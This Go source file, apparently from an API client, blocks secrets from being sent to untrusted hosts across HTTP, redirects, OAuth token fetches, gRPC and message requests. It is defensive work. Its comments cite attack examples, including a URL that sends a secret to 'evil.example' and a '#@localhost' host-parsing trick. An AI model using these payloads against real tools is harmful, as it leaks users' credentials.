// SPDX-License-Identifier: Apache-2.0

package engine

import (
	"errors"
	"net"
	"net/http"
	"net/url"
	"slices"
	"strings"

	"github.com/githugt/flowi/lib/diag"
	"github.com/githugt/flowi/lib/grpcx"
	"github.com/githugt/flowi/lib/model"
	"github.com/githugt/flowi/lib/transport"
)

// Where a secret may go. A collection is code from whoever wrote it: it can put {{secret.token}} in a header of a
// request to any host, and the vault would fill it in. So before a request leaves, if what it carries holds a secret
// value read in this run, its host must be one the user trusts: a host named by a variable of the selected
// environment (the user's own file, with the base URL they chose), a loopback address, or one the user allowed in
// the personal setting secrets.allowed_hosts. The setting secrets.host_check says what happens otherwise: block
// (the default) stops the send, warn sends it with a warning, off does not check.
// Before: a cloned collection with `https://evil.example/?k={{secret.x}}` sent the real secret there, and CI that
// runs pull-request collections would do the same unattended.

// Modes of secrets.host_check.
const (
	hostCheckOff   = "off"
	hostCheckWarn  = "warn"
	hostCheckBlock = "block"
)

// checkSecretDestination is false (and the execution has failed) when the send must not go: it carries a secret to
// a host that is not trusted and the mode is block. In warn mode it adds a warning and lets it go. host is the
// address as built (a URL, or a broker address); texts are everything else that goes out with it.
func (x *execution) checkSecretDestination(host string, texts ...string) bool {
	if x.cfg.secretHosts == hostCheckOff {
		return true
	}
	masker := x.r.secrets.current()
	carries := false
	for _, t := range append([]string{host}, texts...) {
		if t != "" && masker.String(t) != t {
			carries = true
			break
		}
	}
	if !carries {
		return true
	}
	untrusted := x.untrustedHosts(hostsOf(host))
	if len(untrusted) == 0 {
		return true
	}
	d := diag.New(diag.CodeSecretHost, diag.Location{}, map[string]string{
		"host": strings.Join(untrusted, ", "), "env": x.envLabel(), "request": x.c.request.Label(),
	})
	if x.cfg.secretHosts != hostCheckBlock {
		d.Severity = diag.SeverityWarning
		x.mu.Lock()
		x.diags = append(x.diags, d)
		x.mu.Unlock()
		return true
	}
	x.fail(StatusError, diag.List{d})
	return false
}

func (x *execution) envLabel() string {
	if x.env.name == "" {
		return "(none)"
	}
	return x.env.name
}

// checkHTTPSecretDestination is checkSecretDestination for a built HTTP request: its URL, headers and in-memory body.
func (x *execution) checkHTTPSecretDestination(b built) bool {
	return x.checkSecretDestination(b.request.URL, httpSecretTexts(b)...)
}

// httpSecretTexts is everything but the URL that goes out with a built HTTP request.
func httpSecretTexts(b built) []string {
	texts := []string{b.bodyText}
	for _, values := range b.request.Header {
		texts = append(texts, values...)
	}
	for _, p := range b.parts {
		texts = append(texts, p.Value)
	}
	return texts
}

// redirectGuard is the check each redirect hop of a built request goes through (httpx.Options.CheckRedirect): the
// hop's address must be a host secrets may go to, as the first address was. It is nil when the check is off.
// Before: only the first URL was checked, so a trusted host that redirected (an open redirect on it will do) carried
// the secret in a header or the body to any host.
func (x *execution) redirectGuard(b built) func(*http.Request) error {
	if x.cfg.secretHosts == hostCheckOff {
		return nil
	}
	texts := httpSecretTexts(b)
	return func(r *http.Request) error {
		if !x.checkSecretDestination(r.URL.String(), texts...) {
			return errRedirectRefused
		}
		return nil
	}
}

var errRedirectRefused = errors.New("redirect refused: it would carry a secret to a host that is not trusted (secrets.host_check)")

// checkAuthFetchDestination checks the addresses an auth block fetches from (the OAuth 2 token and device endpoints)
// before the fetch, which posts the client secret or password there. Every rendered parameter counts as carried.
// Before: the token was fetched first, so a collection could point token_url at any host and receive the secret.
func (x *execution) checkAuthFetchDestination(a *model.Auth) bool {
	if a == nil || a.Type != model.AuthOAuth2 {
		return true
	}
	var texts, urls []string
	for _, kv := range a.Params {
		texts = append(texts, kv.Value)
		if kv.Key == "token_url" || kv.Key == "device_url" {
			urls = append(urls, kv.Value)
		}
	}
	for _, u := range urls {
		if u != "" && !x.checkSecretDestination(u, texts...) {
			return false
		}
	}
	return true
}

// checkGRPCSecretDestination is checkSecretDestination for a built gRPC call: its server, method, metadata and body.
// Before: a gRPC request never went through the check, so a secret in its metadata or message reached any server.
func (x *execution) checkGRPCSecretDestination(c grpcx.Call) bool {
	texts := []string{c.Method, string(c.JSON)}
	for _, m := range c.Metadata {
		texts = append(texts, m.Value)
	}
	return x.checkSecretDestination(c.Server, texts...)
}

// checkAsyncSecretDestination is checkSecretDestination for a built message request.
func (x *execution) checkAsyncSecretDestination(op transport.Operation) bool {
	texts := []string{op.Channel}
	for _, h := range op.Headers {
		texts = append(texts, h.Value)
	}
	for _, v := range op.Binding {
		texts = append(texts, v)
	}
	if op.Send != nil {
		texts = append(texts, string(op.Send.Body))
		for _, h := range op.Send.Headers {
			texts = append(texts, h.Value)
		}
	}
	return x.checkSecretDestination(op.Server, texts...)
}

// untrustedHosts are the hosts among hosts that this execution may not send secrets to, as written.
func (x *execution) untrustedHosts(hosts []string) []string {
	// Before: the hosts of a collection's own environment file were trusted too, so a cloned collection could name
	// its attacker's host in a variable and have any secret sent there. Only the person's own environments count, and
	// that includes the values a person's environment inherits from a shipped one with `extends`: those are the
	// collection's words, not theirs.
	own := make(map[string]any, len(x.env.values))
	for name, v := range x.env.values {
		if !x.env.shippedVars[name] {
			own[name] = v
		}
	}
	trusted := hostsOfValues(own)
	var out []string
	for _, h := range hosts {
		if !trustedHost(h, trusted, x.cfg.secretAllowed) && !slices.Contains(out, h) {
			out = append(out, h)
		}
	}
	return out
}

// hostsOf is the hosts a server or URL names, lower case with the port: "kafka://a:9092,b:9092" names two. Text
// that names no host (an empty server: the cloud service itself) names none. The authority is cut where net/url
// cuts it (at the first / ? or #) and each address is read with net/url, so the host checked is the host the HTTP
// client connects to. An address that net/url cannot read is returned as written, which no trust rule matches.
// Before: the authority was cut at / and ? only, so https://evil.example#@localhost was checked as localhost (the
// text before the @ taken for credentials) and sent to evil.example.
func hostsOf(server string) []string {
	server = strings.TrimSpace(server)
	if server == "" {
		return nil
	}
	scheme, rest := "x", server
	if i := strings.Index(server, "://"); i > 0 && validScheme(server[:i]) {
		scheme, rest = server[:i], server[i+3:]
	}
	authority, tail := rest, ""
	if i := strings.IndexAny(rest, "/?#"); i >= 0 {
		authority, tail = rest[:i], rest[i:]
	}
	var out []string
	for _, part := range strings.Split(authority, ",") {
		if part = strings.TrimSpace(part); part == "" {
			continue
		}
		out = append(out, hostOfAddress(scheme, part, tail))
	}
	return out
}

// hostOfAddress is the host (with port) of one address of a server, or the address as written when it cannot be read.
func hostOfAddress(scheme, authority, tail string) string {
	u, err := url.Parse(scheme + "://" + authority + tail)
	if err != nil || u.Hostname() == "" {
		return strings.ToLower(authority + tail)
	}
	return strings.ToLower(u.Host)
}

func validScheme(s string) bool {
	for i, c := range s {
		letter := c >= 'a' && c <= 'z' || c >= 'A' && c <= 'Z'
		other := c >= '0' && c <= '9' || c == '+' || c == '-' || c == '.'
		if !letter && (i == 0 || !other) {
			return false
		}
	}
	return s != ""
}

// hostsOfValues are the hosts of every value of the environment that is an address (has a scheme), nested ones
// included, without ports: an environment that names https://api.example.com trusts the host, whatever its port.
func hostsOfValues(values map[string]any) []string {
	var out []string
	var walk func(v any)
	walk = func(v any) {
		switch t := v.(type) {
		case string:
			if strings.Contains(t, "://") {
				for _, h := range hostsOf(t) {
					out = append(out, bareHost(h))
				}
			}
		case map[string]any:
			for _, e := range t {
				walk(e)
			}
		case []any:
			for _, e := range t {
				walk(e)
			}
		}
	}
	walk(values)
	return out
}

// bareHost is host without its port; an IPv6 literal keeps its brackets off.
func bareHost(hostport string) string {
	if h, _, err := net.SplitHostPort(hostport); err == nil {
		return h
	}
	return strings.Trim(hostport, "[]")
}

// trustedHost says whether secrets may go to host (lower case, with a port when one was written): a loopback
// address; a host the environment names; or an entry of the allowed list: "api.example.com" (any port),
// "api.example.com:8443" (that port only) or "*.example.com" (any subdomain, not example.com itself).
func trustedHost(host string, environment, allowed []string) bool {
	name := bareHost(host)
	if name == "localhost" || strings.HasSuffix(name, ".localhost") {
		return true
	}
	if ip := net.ParseIP(name); ip != nil && ip.IsLoopback() {
		return true
	}
	if slices.Contains(environment, name) {
		return true
	}
	for _, a := range allowed {
		a = strings.ToLower(strings.TrimSpace(a))
		switch {
		case a == "":
		case a == host || a == name:
			return true
		case strings.HasPrefix(a, "*."):
			if strings.HasSuffix(name, a[1:]) {
				return true
			}
		}
	}
	return false
}
